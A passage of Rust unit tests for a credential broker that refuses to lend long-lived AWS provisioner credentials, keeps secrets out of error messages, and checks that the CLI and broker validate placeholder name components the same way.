        add_service_credential(&config, bare, Some(PASSPHRASE.into()), true, "added").unwrap();
        let bare_spec = ConnectorBindingSpec {
            connector: "fixture-connector".into(),
            service: "stripe".into(),
            credential: "bare".into(),
            manifest_hosts: None,
        };
        assert!(load_connector_relay(unlocked(&config), &[bare_spec]).is_err());
    }

    /// The endpoint broker refuses an `aws-provisioner` credential (AWC-AREQ2):
    /// even a manifest that names it with an egress host gets no binding, and
    /// the refusal does not quote the secret. Negative control: the same
    /// binding of an ordinary static key under another name succeeds.
    #[test]
    fn the_broker_refuses_to_bind_an_aws_provisioner_credential() {
        let dir = tempfile::TempDir::new().unwrap();
        let config = enrolled_vault(&dir);
        let payload = json!({
            "name": "prov", "service": "aws", "kind": "aws_provisioner",
            "secret": "AWS-LONG-LIVED-SECRET-HALF",
            "allowed_egress_hosts": ["sts.amazonaws.com"],
        });
        unlocked(&config)
            .seal_service_credential("prov", "aws", payload.to_string().as_bytes())
            .unwrap();
        let mut plain = ServiceCredentialInput::new(
            "plain".into(),
            "aws".into(),
            ServiceCredentialKind::ApiKey,
            "PLAIN-KEY".into(),
        );
        plain.allowed_egress_hosts = vec!["sts.amazonaws.com".into()];
        add_service_credential(&config, plain, Some(PASSPHRASE.into()), true, "added").unwrap();
        let spec = |credential: &str| ConnectorBindingSpec {
            connector: "fixture-connector".into(),
            service: "aws".into(),
            credential: credential.into(),
            manifest_hosts: Some(vec!["sts.amazonaws.com".into()]),
        };
        let err = match load_connector_relay(unlocked(&config), &[spec("prov")]) {
            Ok(_) => panic!("the provisioner credential must not be bound"),
            Err(e) => format!("{e:#}"),
        };
        assert!(err.contains("never lent"), "{err}");
        assert!(!err.contains("AWS-LONG-LIVED-SECRET-HALF"), "{err}");
        assert!(
            load_connector_relay(unlocked(&config), &[spec("plain")]).is_ok(),
            "negative control: an ordinary key binds"
        );
    }

    /// The CLI's placeholder-component rule and the broker's must agree (the
    /// CLI compiles on Windows, the broker does not); both now delegate to
    /// `ah_domain_types::egress_host::is_valid_broker_ref_component`, and this
    /// pins that neither drifts away from it again.
    #[test]
    fn the_cli_and_broker_agree_on_placeholder_components() {
        let long_ok = "x".repeat(64);
        let too_long = "x".repeat(65);
        for name in [
            "",
            "a",
            "a-b_c",
            "a.b",
            "a:b",
            "a b",
            "é",
            long_ok.as_str(),
            too_long.as_str(),
        ] {
            assert_eq!(
                is_valid_ref_component(name),
                ah_credential_broker::destination::is_valid_ref_component(name),
                "{name:?}"
            );
        }
    }
}
